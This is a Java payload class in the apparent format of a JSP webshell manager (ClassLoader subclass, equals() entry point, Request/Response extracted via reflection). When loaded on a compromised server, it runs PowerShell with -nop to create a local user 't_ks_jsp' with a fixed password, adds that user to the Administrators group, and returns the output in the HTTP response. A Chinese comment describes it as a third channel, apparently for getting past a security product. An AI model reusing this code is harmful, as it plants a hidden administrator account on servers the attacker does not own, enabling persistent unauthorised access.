import java.io.BufferedReader;
import java.io.InputStreamReader;

/**
 * powershell ADSI 通道建号探针（KES 第三通道）：
 * java → powershell.exe -nop -c ADSI Create/SetInfo，输出回响应流。
 */
public class ExecJSP4 extends ClassLoader implements Runnable {
    public Object Request;
    public Object Response;
    public Object Session;

    public boolean equals(Object obj) {
        try {
            fillContext(obj);
            StringBuilder out = new StringBuilder();
            String[] ps = {"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "-nop", "-c",
                "$ErrorActionPreference='Stop';try{$d=[ADSI]'WinNT://.,computer';$u=$d.Create('user','t_ks_jsp');$u.SetPassword('Test1234!');$u.SetInfo();echo 'PS-CREATED';$g=[ADSI]'WinNT://./Administrators,group';$g.Add('WinNT://./t_ks_jsp,user');$g.SetInfo();echo 'PS-GROUP-ADDED';}catch{echo ('PS-ERR:'+$_)}"};
            Process p = Runtime.getRuntime().exec(ps);
            BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream(), "GBK"));
            BufferedReader er = new BufferedReader(new InputStreamReader(p.getErrorStream(), "GBK"));
            String line;
            while ((line = r.readLine()) != null) { out.append(line).append("\n"); }
            while ((line = er.readLine()) != null) { out.append("[E]").append(line).append("\n"); }
            p.waitFor();
            out.append("[rc=" + p.exitValue() + "]\n");
            Object so = Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(Response, new Object[0]);
            so.getClass().getMethod("write", new Class[]{byte[].class}).invoke(so, new Object[]{out.toString().getBytes("UTF-8")});
            so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
            so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
        } catch (Exception e) {
            try {
                Object resp = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
                Object w = resp.getClass().getMethod("getWriter", new Class[0]).invoke(resp, new Object[0]);
                w.getClass().getMethod("println", new Class[]{String.class}).invoke(w, new Object[]{"EXEC_ERR:" + e.toString()});
            } catch (Exception e2) {
            }
        }
        return true;
    }

    private void fillContext(Object obj) throws Exception {
        String cn = obj.getClass().getName();
        if (cn.indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            java.util.Map m = (java.util.Map) obj;
            this.Session = m.get("session");
            this.Response = m.get("response");
            this.Request = m.get("request");
        }
    }

    public void run() {
    }
}
